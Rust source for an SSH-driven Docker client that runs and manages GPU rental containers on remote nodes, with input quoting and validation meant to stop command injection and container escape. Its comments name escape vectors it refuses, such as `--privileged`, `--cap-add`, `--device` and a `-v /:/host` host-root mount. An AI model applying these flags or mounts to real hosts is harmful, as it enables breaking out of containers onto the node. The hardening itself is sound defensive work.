//! SSH-based Docker container client
//!
//! This module provides a client for executing Docker commands over SSH
//! to manage containers on remote node machines.

use anyhow::{Context, Result};
use basilica_common::ssh::{SshConnectionDetails, SshConnectionManager, StandardSshClient};
use serde_json::Value;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;
use tracing::{debug, info, warn};

use super::types::{ContainerInfo, ContainerSpec, ContainerStatus, PortMapping, ResourceUsage};
use crate::ssh::NodeSshCredentials;

/// Node directory under which every rental gets its own volume directory.
/// A node's own extra mount path is added to it per rental.
pub(crate) const DEFAULT_RENTAL_DATA_ROOT: &str = "/var/lib/basilica/rentals";

const MAX_ENV_KEY_LEN: usize = 128;
const MAX_LABEL_KEY_LEN: usize = 128;
const MAX_RENTAL_ID_LEN: usize = 64;

/// POSIX-quote one argument for the remote shell. Every value that comes from a
/// provider, customer or node and ends up in a command line goes through here.
pub(crate) fn quote_arg(arg: &str) -> Result<String> {
    shlex::try_quote(arg)
        .map(|quoted| quoted.into_owned())
        .map_err(|_| anyhow::anyhow!("Argument contains a NUL byte and cannot be quoted"))
}

/// Environment variable names match `^[A-Za-z_][A-Za-z0-9_]{0,127}$`.
pub(crate) fn is_valid_env_key(key: &str) -> bool {
    let mut chars = key.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    key.len() <= MAX_ENV_KEY_LEN && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Label names match `^[A-Za-z0-9][A-Za-z0-9._/-]{0,127}$`.
fn is_valid_label_key(key: &str) -> bool {
    let mut chars = key.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphanumeric() => {}
        _ => return false,
    }
    key.len() <= MAX_LABEL_KEY_LEN
        && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '/' | '-'))
}

/// Rental ids that name a directory on the node: `[A-Za-z0-9-]{1,64}`, no truncation.
fn validate_rental_dir_name(rental_id: &str) -> Result<()> {
    if rental_id.is_empty()
        || rental_id.len() > MAX_RENTAL_ID_LEN
        || !rental_id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-')
    {
        return Err(anyhow::anyhow!(
            "Rental ID is not usable as a directory name"
        ));
    }
    Ok(())
}

/// Check an absolute path lexically: no `.`/`..`/empty segments, no control
/// characters, no `:` or `,` (they delimit `-v` fields). Nothing here touches
/// the verifier's filesystem; the path names a location on the node.
fn validate_lexical_path(path: &str, what: &str) -> Result<()> {
    if !path.starts_with('/') {
        return Err(anyhow::anyhow!("{what} must be an absolute path"));
    }
    if path.chars().any(|c| c.is_control() || c == ':' || c == ',') {
        return Err(anyhow::anyhow!("{what} contains a forbidden character"));
    }
    if path.len() > 1 {
        for segment in path[1..].split('/') {
            if segment.is_empty() || segment == "." || segment == ".." {
                return Err(anyhow::anyhow!("{what} must be normalized"));
            }
        }
    }
    Ok(())
}

/// The only host directory a rental may mount from: `<root>/<rental_id>`.
pub(crate) fn rental_volume_dir(root: &str, rental_id: &str) -> Result<String> {
    validate_rental_dir_name(rental_id)?;
    validate_lexical_path(root, "Node data path")?;
    if root == "/" {
        return Err(anyhow::anyhow!(
            "Node data path must not be the root directory"
        ));
    }
    Ok(format!("{root}/{rental_id}"))
}

/// Volumes are limited to the rental's own directory under one of the node's
/// data roots (the default root or the node's own extra mount path; the
/// directory itself or anything below it), so `-v /:/host` is refused.
pub(crate) fn validate_rental_volume(
    roots: &[&str],
    rental_id: &str,
    host_path: &str,
    container_path: &str,
) -> Result<()> {
    if roots.is_empty() {
        return Err(anyhow::anyhow!(
            "No node data path is configured; host volumes are refused"
        ));
    }
    let allowed: Vec<String> = roots
        .iter()
        .map(|root| rental_volume_dir(root, rental_id))
        .collect::<Result<_>>()?;
    validate_lexical_path(host_path, "Volume host path")?;
    validate_lexical_path(container_path, "Volume container path")?;
    if container_path == "/" {
        return Err(anyhow::anyhow!("Volume container path must not be /"));
    }
    let inside = allowed.iter().any(|dir| {
        host_path == dir
            || host_path
                .strip_prefix(dir.as_str())
                .is_some_and(|rest| rest.starts_with('/'))
    });
    if !inside {
        return Err(anyhow::anyhow!(
            "Volume host path must be inside the rental's data directory ({})",
            allowed.join(" or ")
        ));
    }
    Ok(())
}

fn validate_image_arg(image: &str) -> Result<()> {
    if image.is_empty() || image.starts_with('-') || !image.chars().all(|c| c.is_ascii_graphic()) {
        return Err(anyhow::anyhow!("Invalid image reference"));
    }
    Ok(())
}

/// Build the argv of `docker run` for a rental. The result never contains
/// `--privileged`, `--cap-add`, `--device`, `--pid`, `--security-opt` or a host
/// network, whatever the spec asks for. Output is deterministic (maps are sorted).
pub(crate) fn build_docker_run_args(
    spec: &ContainerSpec,
    rental_id: &str,
    rental_data_roots: &[&str],
) -> Result<Vec<String>> {
    let mut args: Vec<String> = ["docker", "run", "-d", "--rm"]
        .iter()
        .map(|s| s.to_string())
        .collect();

    if spec.command.len() == 1 && spec.command[0] == "/bin/bash" {
        args.push("-it".to_string());
    }

    let sanitized_rental_id: String = rental_id
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '-')
        .take(32)
        .collect();
    args.push("--name".to_string());
    args.push(format!("basilica-{sanitized_rental_id}"));
    args.push("--label".to_string());
    args.push(format!("basilica.rental_id={sanitized_rental_id}"));

    let mut labels: Vec<_> = spec.labels.iter().collect();
    labels.sort();
    for (key, value) in labels {
        if !is_valid_label_key(key) {
            return Err(anyhow::anyhow!("Invalid label name"));
        }
        args.push("--label".to_string());
        args.push(format!("{key}={value}"));
    }

    let mut environment: Vec<_> = spec.environment.iter().collect();
    environment.sort();
    for (key, value) in environment {
        if !is_valid_env_key(key) {
            return Err(anyhow::anyhow!(
                "Invalid environment variable name (must match ^[A-Za-z_][A-Za-z0-9_]{{0,127}}$)"
            ));
        }
        args.push("-e".to_string());
        args.push(format!("{key}={value}"));
    }

    for port in &spec.ports {
        if port.host_port > 65535 || port.container_port == 0 || port.container_port > 65535 {
            return Err(anyhow::anyhow!("Port out of range"));
        }
        let suffix = match port.protocol.to_ascii_lowercase().as_str() {
            "tcp" => "",
            "udp" => "/udp",
            _ => return Err(anyhow::anyhow!("Invalid port protocol")),
        };
        args.push("-p".to_string());
        args.push(format!(
            "{}:{}{}",
            port.host_port, port.container_port, suffix
        ));
    }

    if spec.resources.cpu_cores.is_finite() && spec.resources.cpu_cores > 0.0 {
        args.push("--cpus".to_string());
        args.push(spec.resources.cpu_cores.to_string());
    }
    if spec.resources.memory_mb > 0 {
        args.push("-m".to_string());
        args.push(format!("{}m", spec.resources.memory_mb));
    }

    // GPU access is the only device access a rental gets
    args.push("--gpus".to_string());
    args.push("all".to_string());
    args.push("--runtime".to_string());
    args.push("nvidia".to_string());

    for volume in &spec.volumes {
        validate_rental_volume(
            rental_data_roots,
            rental_id,
            &volume.host_path,
            &volume.container_path,
        )?;
        args.push("-v".to_string());
        args.push(if volume.read_only {
            format!("{}:{}:ro", volume.host_path, volume.container_path)
        } else {
            format!("{}:{}", volume.host_path, volume.container_path)
        });
    }

    // Capabilities requested by the customer are never granted
    if !spec.capabilities.is_empty() {
        warn!(
            rental_id = rental_id,
            "Ignoring requested container capabilities"
        );
    }

    match spec.network.mode.as_str() {
        "" => {}
        mode @ ("bridge" | "none") => {
            args.push("--network".to_string());
            args.push(mode.to_string());
        }
        _ => return Err(anyhow::anyhow!("Network mode is not allowed")),
    }

    for dns in &spec.network.dns {
        let ip: std::net::IpAddr = dns
            .parse()
            .map_err(|_| anyhow::anyhow!("DNS server must be an IP address"))?;
        args.push("--dns".to_string());
        args.push(ip.to_string());
    }

    let mut extra_hosts: Vec<_> = spec.network.extra_hosts.iter().collect();
    extra_hosts.sort();
    for (hostname, ip) in extra_hosts {
        let valid_name = hostname.starts_with(|c: char| c.is_ascii_alphanumeric())
            && hostname.len() <= 253
            && hostname
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-');
        let ip: std::net::IpAddr = ip
            .parse()
            .map_err(|_| anyhow::anyhow!("Extra host address must be an IP address"))?;
        if !valid_name {
            return Err(anyhow::anyhow!("Invalid extra host name"));
        }
        args.push("--add-host".to_string());
        // docker expects IPv6 literals unbracketed here
        args.push(format!("{hostname}:{ip}"));
    }

    // docker takes one executable for --entrypoint; its arguments follow the image
    if let Some((entrypoint, entrypoint_args)) = spec.entrypoint.split_first() {
        args.push("--entrypoint".to_string());
        args.push(entrypoint.clone());
        validate_image_arg(&spec.image)?;
        args.push(spec.image.clone());
        args.extend(entrypoint_args.iter().cloned());
    } else {
        validate_image_arg(&spec.image)?;
        args.push(spec.image.clone());
    }
    args.extend(spec.command.iter().cloned());

    Ok(args)
}

/// The `docker run` command line, every argument POSIX-quoted.
pub(crate) fn build_docker_run_command(
    spec: &ContainerSpec,
    rental_id: &str,
    rental_data_roots: &[&str],
) -> Result<String> {
    let args = build_docker_run_args(spec, rental_id, rental_data_roots)?;
    let quoted: Result<Vec<String>> = args.iter().map(|arg| quote_arg(arg)).collect();
    Ok(quoted?.join(" "))
}

/// SSH-based Docker client for container management
#[derive(Clone)]
pub struct ContainerClient {
    /// SSH client for command execution
    ssh_client: Arc<StandardSshClient>,
    /// SSH connection details for command execution
    ssh_details: SshConnectionDetails,
    /// SSH log level to control verbosity (ERROR, QUIET, FATAL, INFO, VERBOSE, DEBUG)
    ssh_log_level: Option<String>,
    /// Per-node SSH credentials the client connects with
    node_credentials: Option<Arc<NodeSshCredentials>>,
    /// Node directory under which each rental gets its own volume directory
    rental_data_roots: Vec<String>,
}

impl ContainerClient {
    /// Parse SSH connection string to extract components
    /// Handles formats like "user@host:port", "user@host", "user@[ipv6]:port", "user@[ipv6]"
    fn parse_ssh_connection(connection: &str) -> Result<(String, String, u16)> {
        let (username, host_port) = connection
            .split_once('@')
            .ok_or_else(|| anyhow::anyhow!("Invalid SSH connection format: missing '@'"))?;

        let (host, port) = if host_port.starts_with('[') {
            let closing_bracket = host_port
                .find(']')
                .ok_or_else(|| anyhow::anyhow!("Invalid IPv6 format: missing closing bracket"))?;

            let host = &host_port[1..closing_bracket];

            let port =
                match host_port.get(closing_bracket + 1..) {
                    Some(rest) if rest.starts_with(':') && rest.len() > 1 => rest[1..]
                        .parse::<u16>()
                        .map_err(|_| anyhow::anyhow!("Invalid port number: {}", &rest[1..]))?,
                    Some("") | None => 22,
                    Some(rest) => {
                        return Err(anyhow::anyhow!(
                        "Invalid IPv6 format: unexpected characters after closing bracket: '{}'",
                        rest
                    ))
                    }
                };

            (host.to_string(), port)
        } else if let Some((h, p)) = host_port.rsplit_once(':') {
            if h.contains(':') {
                (host_port.to_string(), 22)
            } else {
                let port_num = p
                    .parse::<u16>()
                    .map_err(|_| anyhow::anyhow!("Invalid port number: {}", p))?;
                (h.to_string(), port_num)
            }
        } else {
            (host_port.to_string(), 22)
        };

        Ok((username.to_string(), host, port))
    }

    /// Create an unpinned container client for tests; production clients come
    /// from `container_client_for_node`, which pins the node's host keys
    #[cfg(test)]
    pub fn new(ssh_connection: String, ssh_private_key_path: Option<PathBuf>) -> Result<Self> {
        let (username, host, port) = Self::parse_ssh_connection(&ssh_connection)?;

        let private_key_path = ssh_private_key_path
            .ok_or_else(|| anyhow::anyhow!("SSH private key path is required"))?;

        let ssh_config = basilica_common::ssh::SshConnectionConfig {
            strict_host_key_checking: false,
            known_hosts_file: None,
            connection_timeout: Duration::from_secs(10),
            execution_timeout: Some(Duration::from_secs(300)),
            ..Default::default()
        };

        let ssh_client = Arc::new(StandardSshClient::with_config(ssh_config));

        let ssh_details = SshConnectionDetails {
            host,
            username,
            port,
            private_key_path,
            timeout: Duration::from_secs(10),
        };

        Ok(Self {
            ssh_client,
            ssh_details,
            ssh_log_level: Some("ERROR".to_string()),
            node_credentials: None,
            rental_data_roots: vec![DEFAULT_RENTAL_DATA_ROOT.to_string()],
        })
    }

    /// Give the client the per-node credentials manager
    pub fn with_node_credentials(mut self, node_credentials: Arc<NodeSshCredentials>) -> Self {
        self.node_credentials = Some(node_credentials);
        self
    }

    /// Set the node directories that hold the per-rental volume directories
    /// (the default root plus the node's extra mount path, when it has one)
    pub fn with_rental_data_roots(mut self, roots: Vec<String>) -> Self {
        self.rental_data_roots = roots;
        self
    }

    pub fn node_credentials(&self) -> Option<&Arc<NodeSshCredentials>> {
        self.node_credentials.as_ref()
    }

    /// Create a container client with an existing SSH client (for dependency injection)
    pub fn with_ssh_client(
        ssh_connection: String,
        ssh_client: Arc<StandardSshClient>,
        ssh_private_key_path: PathBuf,
        ssh_log_level: Option<String>,
    ) -> Result<Self> {
        let (username, host, port) = Self::parse_ssh_connection(&ssh_connection)?;

        let ssh_details = SshConnectionDetails {
            host,
            username,
            port,
            private_key_path: ssh_private_key_path,
            timeout: Duration::from_secs(10),
        };

        Ok(Self {
            ssh_client,
            ssh_details,
            ssh_log_level,
            node_credentials: None,
            rental_data_roots: vec![DEFAULT_RENTAL_DATA_ROOT.to_string()],
        })
    }

    /// Set SSH log level for runtime configuration
    pub fn set_ssh_log_level(&mut self, log_level: Option<String>) {
        self.ssh_log_level = log_level;
    }

    /// Execute a command over SSH using StandardSshClient
    pub async fn execute_ssh_command(&self, command: &str) -> Result<String> {
        // Only the program and its first argument: `docker run` carries the
        // customer's environment values
        debug!(
            "Executing SSH command: {}",
            command
                .split_whitespace()
                .take(2)
                .collect::<Vec<_>>()
                .join(" ")
        );

        self.ssh_client
            .execute_command(&self.ssh_details, command, true)
            .await
            .context("Failed to execute SSH command")
    }

    /// Deploy a container based on the specification
    pub async fn deploy_container(
        &self,
        spec: &ContainerSpec,
        rental_id: &str,
    ) -> Result<ContainerInfo> {
        info!(
            rental_id = rental_id,
            "Deploying container for rental {rental_id}"
        );

        let container_name = format!("basilica-{}", self.sanitize_rental_id(rental_id));
        let roots: Vec<&str> = self.rental_data_roots.iter().map(String::as_str).collect();
        let final_cmd = build_docker_run_command(spec, rental_id, &roots)
            .context("Rejected container specification")?;

        let container_id = self
            .execute_ssh_command(&final_cmd)
            .await
            .context("Failed to create container")?
            .trim()
            .to_string();

        // The node produced this value and it is interpolated into later commands
        let validated_container_id = self.validate_container_id(&container_id)?;

        info!(
            rental_id = rental_id,
            container_id = container_id,
            "Container {} created with ID: {}",
            container_name,
            container_id
        );

        // Get container info
        let inspect_cmd = format!("docker inspect {validated_container_id}");
        let inspect_output = self
            .execute_ssh_command(&inspect_cmd)
            .await
            .context("Failed to inspect container")?;

        let inspect_data: Vec<Value> = serde_json::from_str(&inspect_output)
            .context("Failed to parse container inspect data")?;

        if inspect_data.is_empty() {
            return Err(anyhow::anyhow!("Container not found after creation"));
        }

        let container_data = &inspect_data[0];

        // Extract port mappings and deduplicate
        // Docker returns multiple bindings per port (typically IPv4 and IPv6)
        let mut mapped_ports = Vec::new();
        let mut seen_ports = std::collections::HashSet::new();

        if let Some(ports) = container_data["NetworkSettings"]["Ports"].as_object() {
            for (container_port_proto, bindings) in ports {
                if let Some(bindings_arr) = bindings.as_array() {
                    for binding in bindings_arr {
                        if let (Some(host_port), Some(container_port)) = (
                            binding["HostPort"].as_str(),
                            container_port_proto.split('/').next(),
                        ) {
                            let protocol = container_port_proto
                                .split('/')
                                .nth(1)
                                .unwrap_or("tcp")
                                .to_string();

                            let container_port_num: u32 = container_port.parse().unwrap_or(0);
                            let host_port_num: u32 = host_port.parse().unwrap_or(0);

                            // Create a unique key for this port mapping
                            let key = (container_port_num, host_port_num, protocol.clone());

                            // Only add if we haven't seen this exact mapping before
                            if seen_ports.insert(key) {
                                mapped_ports.push(PortMapping {
                                    container_port: container_port_num,
                                    host_port: host_port_num,
                                    protocol,
                                });
                            }
                        }
                    }
                }
            }
        }

        Ok(ContainerInfo {
            container_id: container_id.clone(),
            container_name,
            mapped_ports,
            status: "running".to_string(),
            labels: spec.labels.clone(),
        })
    }

    /// Get container status
    pub async fn get_container_status(&self, container_id: &str) -> Result<ContainerStatus> {
        let validated_container_id = self.validate_container_id(container_id)?;
        let inspect_cmd = format!("docker inspect {validated_container_id}");
        let output = self
            .execute_ssh_command(&inspect_cmd)
            .await
            .context("Failed to inspect container")?;

        let data: Vec<Value> = serde_json::from_str(&output)?;
        if data.is_empty() {
            return Err(anyhow::anyhow!("Container not found"));
        }

        let container = &data[0];
        let state = &container["State"];

        Ok(ContainerStatus {
            container_id: container_id.to_string(),
            state: state["Status"].as_str().unwrap_or("unknown").to_string(),
            exit_code: state["ExitCode"].as_i64().map(|c| c as i32),
            health: container["State"]["Health"]["Status"]
                .as_str()
                .unwrap_or("none")
                .to_string(),
            started_at: state["StartedAt"]
                .as_str()
                .and_then(|s| chrono::DateTime::parse_from_rfc3339(s).ok())
                .map(|dt| dt.with_timezone(&chrono::Utc)),
            finished_at: state["FinishedAt"]
                .as_str()
                .and_then(|s| chrono::DateTime::parse_from_rfc3339(s).ok())
                .map(|dt| dt.with_timezone(&chrono::Utc)),
        })
    }

    /// Get container resource usage
    pub async fn get_resource_usage(&self, container_id: &str) -> Result<ResourceUsage> {
        let validated_container_id = self.validate_container_id(container_id)?;
        let stats_cmd = format!("docker stats {validated_container_id} --no-stream --format json");
        let output = self
            .execute_ssh_command(&stats_cmd)
            .await
            .context("Failed to get container stats")?;

        let stats: Value = serde_json::from_str(&output)?;

        // Parse CPU percentage
        let cpu_percent = stats["CPUPerc"]
            .as_str()
            .and_then(|s| s.trim_end_matches('%').parse::<f64>().ok())
            .unwrap_or(0.0);

        // Parse memory usage
        let mem_usage = stats["MemUsage"].as_str().unwrap_or("0MiB / 0MiB");
        let memory_mb = self.parse_memory_usage(mem_usage);

        // Get network and disk I/O
        let net_io = stats["NetIO"].as_str().unwrap_or("0B / 0B");
        let (network_rx_bytes, network_tx_bytes) = self.parse_network_io(net_io);

        let block_io = stats["BlockIO"].as_str().unwrap_or("0B / 0B");
        let (disk_read_bytes, disk_write_bytes) = self.parse_block_io(block_io);

        // TODO: Get GPU usage if available
        let gpu_usage = Vec::new();

        Ok(ResourceUsage {
            cpu_percent,
            memory_mb,
            disk_read_bytes,
            disk_write_bytes,
            network_rx_bytes,
            network_tx_bytes,
            gpu_usage,
        })
    }

    /// Stop a container
    pub async fn stop_container(&self, container_id: &str, force: bool) -> Result<()> {
        let validated_container_id = self.validate_container_id(container_id)?;
        let stop_cmd = if force {
            format!("docker kill {validated_container_id}")
        } else {
            format!("docker stop {validated_container_id}")
        };

        self.execute_ssh_command(&stop_cmd)
            .await
            .context("Failed to stop container")?;

        info!("Container {} stopped", container_id);
        Ok(())
    }

    /// Remove a container
    pub async fn remove_container(&self, container_id: &str) -> Result<()> {
        let validated_container_id = self.validate_container_id(container_id)?;
        // There are some cases where just having `--rm` flag during container creation is
        // not enough, so we also specify the `-v` flag to remove the volume associated with the container.
        let rm_cmd = format!("docker rm -v -f {validated_container_id}");

        self.execute_ssh_command(&rm_cmd)
            .await
            .context("Failed to remove container")?;

        info!("Container {} removed", container_id);
        Ok(())
    }

    /// Restart a container (docker restart)
    pub async fn restart_container(&self, container_id: &str, timeout_secs: u64) -> Result<()> {
        let validated_container_id = self.validate_container_id(container_id)?;
        let restart_cmd = format!(
            "docker restart -t {} {}",
            timeout_secs, validated_container_id
        );

        self.execute_ssh_command(&restart_cmd)
            .await
            .context("Failed to restart container")?;

        info!("Container {} restart initiated", container_id);

        // Wait for container to be running (with timeout)
        self.wait_for_container_running(container_id, Duration::from_secs(30))
            .await?;

        Ok(())
    }

    /// Wait for container to reach running state
    async fn wait_for_container_running(
        &self,
        container_id: &str,
        timeout: Duration,
    ) -> Result<()> {
        let start = std::time::Instant::now();

        loop {
            if start.elapsed() > timeout {
                return Err(anyhow::anyhow!(
                    "Timeout waiting for container {} to start after restart",
                    container_id
                ));
            }

            let status = self.get_container_status(container_id).await?;
            if status.state == "running" {
                info!("Container {} is running", container_id);
                return Ok(());
            }

            tokio::time::sleep(Duration::from_secs(2)).await;
        }
    }

    /// Stream container logs using StandardSshClient streaming
    pub async fn stream_logs(
        &self,
        container_id: &str,
        follow: bool,
        tail_lines: Option<u32>,
    ) -> Result<tokio::process::Child> {
        let mut docker_cmd_parts = vec!["docker".to_string(), "logs".to_string()];

        if follow {
            docker_cmd_parts.push("-f".to_string());
        }

        if let Some(lines) = tail_lines {
            docker_cmd_parts.push("--tail".to_string());
            docker_cmd_parts.push(lines.to_string());
        }

        docker_cmd_parts.push("--timestamps".to_string());

        let validated_container_id = self.validate_container_id(container_id)?;
        docker_cmd_parts.push(validated_container_id.to_string());

        let docker_cmd = docker_cmd_parts.join(" ");

        debug!("Streaming container logs: {}", docker_cmd);

        self.ssh_client
            .execute_command_streaming(&self.ssh_details, &docker_cmd)
            .await
            .context("Failed to start log streaming")
    }

    /// Parse memory usage string (e.g., "100MiB / 1GiB")
    fn parse_memory_usage(&self, mem_usage: &str) -> i64 {
        let parts: Vec<&str> = mem_usage.split(" / ").collect();
        if parts.is_empty() {
            return 0;
        }

        let used = parts[0].trim();
        self.parse_size_string(used)
    }

    /// Parse network I/O string (e.g., "1.5MB / 2.3MB")
    fn parse_network_io(&self, net_io: &str) -> (i64, i64) {
        let parts: Vec<&str> = net_io.split(" / ").collect();
        if parts.len() != 2 {
            return (0, 0);
        }

        let rx = self.parse_size_string(parts[0].trim());
        let tx = self.parse_size_string(parts[1].trim());
        (rx, tx)
    }

    /// Parse block I/O string
    fn parse_block_io(&self, block_io: &str) -> (i64, i64) {
        self.parse_network_io(block_io)
    }

    /// Validate and sanitize container ID to prevent command injection
    fn validate_container_id<'a>(&self, container_id: &'a str) -> Result<&'a str> {
        if container_id.is_empty() {
            return Err(anyhow::anyhow!("Container ID cannot be empty"));
        }

        if !container_id.chars().all(|c| c.is_ascii_alphanumeric()) {
            return Err(anyhow::anyhow!("Invalid container ID format"));
        }

        if container_id.len() > 64 {
            return Err(anyhow::anyhow!("Container ID too long"));
        }

        Ok(container_id)
    }

    /// Sanitize rental ID for use in container names
    fn sanitize_rental_id(&self, rental_id: &str) -> String {
        rental_id
            .chars()
            .filter(|c| c.is_alphanumeric() || *c == '-')
            .take(32) // Limit length
            .collect()
    }

    /// Parse size string with units (e.g., "100MB", "1.5GiB")
    fn parse_size_string(&self, size_str: &str) -> i64 {
        let size_str = size_str.trim();

        // Extract number and unit
        let (num_str, unit) = if let Some(idx) = size_str.find(|c: char| c.is_alphabetic()) {
            (&size_str[..idx], &size_str[idx..])
        } else {
            (size_str, "")
        };

        let num: f64 = num_str.parse().unwrap_or(0.0);

        let multiplier = match unit.to_uppercase().as_str() {
            "B" => 1,
            "KB" | "KIB" => 1024,
            "MB" | "MIB" => 1024 * 1024,
            "GB" | "GIB" => 1024 * 1024 * 1024,
            _ => 1,
        };

        (num * multiplier as f64) as i64
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_ssh_connection_ipv4_with_port() {
        let result = ContainerClient::parse_ssh_connection("user@192.168.1.100:2222");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "192.168.1.100");
        assert_eq!(port, 2222);
    }

    #[test]
    fn test_parse_ssh_connection_ipv4_default_port() {
        let result = ContainerClient::parse_ssh_connection("user@192.168.1.100");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "192.168.1.100");
        assert_eq!(port, 22);
    }

    #[test]
    fn test_parse_ssh_connection_hostname_with_port() {
        let result = ContainerClient::parse_ssh_connection("admin@example.com:3000");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "admin");
        assert_eq!(host, "example.com");
        assert_eq!(port, 3000);
    }

    #[test]
    fn test_parse_ssh_connection_hostname_default_port() {
        let result = ContainerClient::parse_ssh_connection("admin@example.com");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "admin");
        assert_eq!(host, "example.com");
        assert_eq!(port, 22);
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_bracketed_with_port() {
        let result = ContainerClient::parse_ssh_connection("user@[2001:db8::1]:2222");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "2001:db8::1");
        assert_eq!(port, 2222);
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_bracketed_default_port() {
        let result = ContainerClient::parse_ssh_connection("user@[2001:db8::1]");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "2001:db8::1");
        assert_eq!(port, 22);
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_full_address_bracketed() {
        let result = ContainerClient::parse_ssh_connection(
            "root@[2001:0db8:85a3:0000:0000:8a2e:0370:7334]:8080",
        );
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "root");
        assert_eq!(host, "2001:0db8:85a3:0000:0000:8a2e:0370:7334");
        assert_eq!(port, 8080);
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_bare_default_port() {
        let result = ContainerClient::parse_ssh_connection("user@2001:db8::1");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "2001:db8::1");
        assert_eq!(port, 22);
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_localhost_bracketed() {
        let result = ContainerClient::parse_ssh_connection("user@[::1]:3000");
        assert!(result.is_ok());
        let (username, host, port) = result.unwrap();
        assert_eq!(username, "user");
        assert_eq!(host, "::1");
        assert_eq!(port, 3000);
    }

    #[test]
    fn test_parse_ssh_connection_missing_at_sign() {
        let result = ContainerClient::parse_ssh_connection("user-example.com:2222");
        assert!(result.is_err());
        assert!(result.unwrap_err().to_string().contains("missing '@'"));
    }

    #[test]
    fn test_parse_ssh_connection_invalid_port() {
        let result = ContainerClient::parse_ssh_connection("user@example.com:abc");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("Invalid port number"));
    }

    #[test]
    fn test_parse_ssh_connection_port_out_of_range() {
        let result = ContainerClient::parse_ssh_connection("user@example.com:99999");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("Invalid port number"));
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_missing_closing_bracket() {
        let result = ContainerClient::parse_ssh_connection("user@[2001:db8::1:2222");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("missing closing bracket"));
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_invalid_characters_after_bracket() {
        let result = ContainerClient::parse_ssh_connection("user@[2001:db8::1]abc");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("unexpected characters after closing bracket"));
    }

    #[test]
    fn test_parse_ssh_connection_ipv6_bracketed_invalid_port() {
        let result = ContainerClient::parse_ssh_connection("user@[2001:db8::1]:invalid");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("Invalid port number"));
    }

    #[test]
    fn test_parse_ssh_connection_hostname_with_invalid_port() {
        let result = ContainerClient::parse_ssh_connection("user@host:name");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("Invalid port number"));
    }

    #[test]
    fn test_validate_container_id_valid() {
        let temp_dir = tempfile::tempdir().unwrap();
        let key_path = temp_dir.path().join("test_key");
        std::fs::write(&key_path, "dummy_key").unwrap();

        let client = ContainerClient::new("user@example.com".to_string(), Some(key_path)).unwrap();

        let result = client.validate_container_id("abc123def456");
        assert!(result.is_ok());
        assert_eq!(result.unwrap(), "abc123def456");
    }

    #[test]
    fn test_validate_container_id_empty() {
        let temp_dir = tempfile::tempdir().unwrap();
        let key_path = temp_dir.path().join("test_key");
        std::fs::write(&key_path, "dummy_key").unwrap();

        let client = ContainerClient::new("user@example.com".to_string(), Some(key_path)).unwrap();

        let result = client.validate_container_id("");
        assert!(result.is_err());
        assert!(result.unwrap_err().to_string().contains("cannot be empty"));
    }

    #[test]
    fn test_validate_container_id_invalid_characters() {
        let temp_dir = tempfile::tempdir().unwrap();
        let key_path = temp_dir.path().join("test_key");
        std::fs::write(&key_path, "dummy_key").unwrap();

        let client = ContainerClient::new("user@example.com".to_string(), Some(key_path)).unwrap();

        let result = client.validate_container_id("abc-123");
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("Invalid container ID format"));
    }

    #[test]
    fn test_sanitize_rental_id() {
        let temp_dir = tempfile::tempdir().unwrap();
        let key_path = temp_dir.path().join("test_key");
        std::fs::write(&key_path, "dummy_key").unwrap();

        let client = ContainerClient::new("user@example.com".to_string(), Some(key_path)).unwrap();

        assert_eq!(client.sanitize_rental_id("rental-123"), "rental-123");
        assert_eq!(client.sanitize_rental_id("rental@#$123"), "rental123");
        assert_eq!(
            client.sanitize_rental_id("a".repeat(40).as_str()),
            "a".repeat(32)
        );
    }

    // ---- docker run argument hardening (C3) ----

    const ROOT: &str = "/var/lib/basilica/rentals";
    const RENTAL: &str = "11111111-2222-3333-4444-555555555555";

    fn spec() -> ContainerSpec {
        ContainerSpec {
            image: "docker.io/library/ubuntu:22.04".to_string(),
            environment: Default::default(),
            ports: vec![],
            resources: super::super::types::ResourceRequirements {
                cpu_cores: 2.0,
                memory_mb: 1024,
                storage_mb: 0,
                gpu_count: 1,
                gpu_types: vec![],
            },
            entrypoint: vec![],
            command: vec![],
            volumes: vec![],
            labels: Default::default(),
            capabilities: vec![],
            network: super::super::types::NetworkConfig {
                mode: "bridge".to_string(),
                dns: vec![],
                extra_hosts: Default::default(),
            },
        }
    }

    /// Tokenise the command the way the remote POSIX shell would.
    fn shell_split(cmd: &str) -> Vec<String> {
        shlex::split(cmd).expect("command must be well-formed shell")
    }

